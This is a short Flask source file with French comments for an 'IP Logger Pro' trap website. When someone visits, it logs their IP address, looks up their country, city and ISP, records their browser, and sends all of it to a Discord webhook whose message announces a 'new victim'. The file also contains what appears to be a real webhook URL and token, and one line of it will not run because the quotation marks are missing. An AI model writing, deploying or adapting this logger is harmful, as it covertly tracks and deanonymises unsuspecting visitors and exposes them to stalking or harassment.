from flask import Flask, request, send_file, jsonify
from discord_webhook import DiscordWebhook, DiscordEmbed
import requests
from datetime import datetime

app = Flask(__name__)

# ⚠️ REMPLACEZ PAR VOTRE WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1470832121764516125/ZYv8ZpeRJILT_Ry35zIPALvXv33xDI6dnobkzwmBfA0yLX-VMfU0kXWuy15iVhsg3TGp"

@app.route('/')
def index():
    # Affiche la page HTML
    return send_file('index.html')

@app.route('/log')
def log_ip():
    # Récupère l'IP du visiteur
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    try:
        # Récupère les infos géo
        geo = requests.get(f'http://ip-api.com/json/{ip}').json()
        
        # Infos supplémentaires
        user_agent = request.headers.get('User-Agent', 'Unknown')
        
        # Crée l'embed Discord
        embed = DiscordEmbed(
            title="🎯 Nouvelle Victime !",
            description="Quelqu'un a visité ton site piège",
            color=0xFF0000
        )
        
        embed.add_embed_field(name="🌐 IP", value=ip, inline=False)
        embed.add_embed_field(name="📍 Pays", value=geo.get('country', 'N/A'), inline=True)
        embed.add_embed_field(name="🏙️ Ville", value=geo.get('city', 'N/A'), inline=True)
        embed.add_embed_field(name="📡 ISP", value=geo.get('isp', 'N/A'), inline=False)
        embed.add_embed_field(name="💻 Navigateur", value=user_agent[:100], inline=False)
        embed.add_embed_field(name="🕐 Heure", value=datetime.now().strftime("%d/%m/%Y %H:%M:%S"), inline=False)
        
        embed.set_footer(text="IP Logger Pro")
        embed.set_timestamp()
        
        # Envoie au webhook Discord
        hook = DiscordWebhook(url=https://discord.com/api/webhooks/1470832121764516125/ZYv8ZpeRJILT_Ry35zIPALvXv33xDI6dnobkzwmBfA0yLX-VMfU0kXWuy15iVhsg3TGp)
        hook.add_embed(embed)
        hook.execute()
        
    except Exception as e:
        print(f"Erreur: {e}")
    
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    # Lance le serveur sur le port 5000
    app.run(host='0.0.0.0', port=5031, debug=False)